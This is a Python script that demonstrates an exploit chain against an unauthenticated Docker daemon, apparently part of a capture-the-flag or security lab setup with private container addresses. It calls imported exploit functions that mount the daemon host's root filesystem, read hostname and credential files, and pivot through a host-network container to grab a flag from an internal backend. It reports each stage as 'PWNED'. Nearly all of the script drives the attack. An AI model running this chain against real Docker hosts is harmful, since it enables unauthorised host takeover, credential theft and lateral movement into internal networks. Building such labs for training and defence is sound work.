#!/usr/bin/env python3
"""
Docker Daemon Exploit Demo — P2

Run this INSIDE the ocs-attacker container:
    docker exec -it ocs-attacker python /tool/demo_docker.py

Or from the host if you have routing to the lab networks:
    python src/demo_docker.py --host 172.30.0.20

The script runs the full exploit chain and prints proof for both
host-FS access and lateral movement to the internal backend.
"""

import sys
import json
import argparse

# Allow running from repo root or from /tool inside the attacker container
sys.path.insert(0, "/tool")
sys.path.insert(0, ".")

from exploits.docker.exploit import detect, exploit_host_access, exploit_lateral_move

TARGET_HOST = "172.30.0.20"   # ocs-dockerd on the frontend network
TARGET_PORT = 2375
BACKEND_HOST = "172.31.0.30"  # ocs-backend on the internal network (not directly reachable)
BACKEND_PORT = 8080


def banner(msg: str) -> None:
    print(f"\n{'='*60}")
    print(f"  {msg}")
    print(f"{'='*60}")


def step(label: str, ok: bool, detail: str = "") -> None:
    status = "[OK]" if ok else "[FAIL]"
    print(f"  {status}  {label}")
    if detail:
        for line in detail.strip().splitlines():
            print(f"       {line}")


def main() -> int:
    parser = argparse.ArgumentParser(description="Docker daemon exploit demo")
    parser.add_argument("--host", default=TARGET_HOST, help="Docker daemon host")
    parser.add_argument("--port", type=int, default=TARGET_PORT, help="Docker daemon port")
    parser.add_argument("--backend-host", default=BACKEND_HOST, help="Internal backend host")
    parser.add_argument("--backend-port", type=int, default=BACKEND_PORT, help="Internal backend port")
    args = parser.parse_args()

    banner("STEP 1: Detection — Docker daemon reachable and unauthenticated?")
    det = detect(args.host, args.port)
    step(
        f"Docker {det.get('version', '?')} API {det.get('api_version', '?')} on {args.host}:{args.port}",
        det["reachable"],
        det.get("error", ""),
    )
    if not det["reachable"]:
        print("\n[!] Target not reachable. Is the lab running?")
        print("    cd environment && docker compose up -d")
        return 1

    banner("STEP 2: Host FS access — read daemon host's root filesystem")
    print("  [*] Pulling busybox image on remote daemon (may take ~30s)...")
    ha = exploit_host_access(args.host, args.port)
    step("Mounted /:/mnt:ro and read /etc/hostname + credentials", ha["success"])
    if ha["success"]:
        print()
        for line in ha["output"].splitlines():
            print(f"  >>> {line}")
    else:
        print(f"  Error: {ha['error']}")

    banner("STEP 3: Lateral movement — pivot to internal backend via Docker daemon")
    print(f"  [*] Target: http://{args.backend_host}:{args.backend_port}/flag.txt")
    print("  [*] Running pivot container with NetworkMode=host (inherits 172.31.0.20)...")
    lm = exploit_lateral_move(args.host, args.port, args.backend_host, args.backend_port)
    step(
        f"Reached internal backend at {args.backend_host}:{args.backend_port}",
        lm["success"],
    )
    if lm["success"]:
        print(f"\n  >>> FLAG: {lm['flag']}")
    else:
        print(f"  Error: {lm['error']}")

    banner("RESULT")
    success = ha.get("success") or lm.get("success")
    print(f"  Host access:      {'PWNED' if ha.get('success') else 'failed'}")
    print(f"  Lateral movement: {'PWNED' if lm.get('success') else 'failed'}")
    print(f"\n  Overall: {'SUCCESS' if success else 'PARTIAL / FAILED'}")

    if success:
        print("""
  Cleanup note: all exploit containers were removed automatically.
  Images (busybox:latest) may remain on the remote daemon; they are
  harmless and will be cleaned when the lab is torn down.
""")

    return 0 if success else 2


if __name__ == "__main__":
    sys.exit(main())
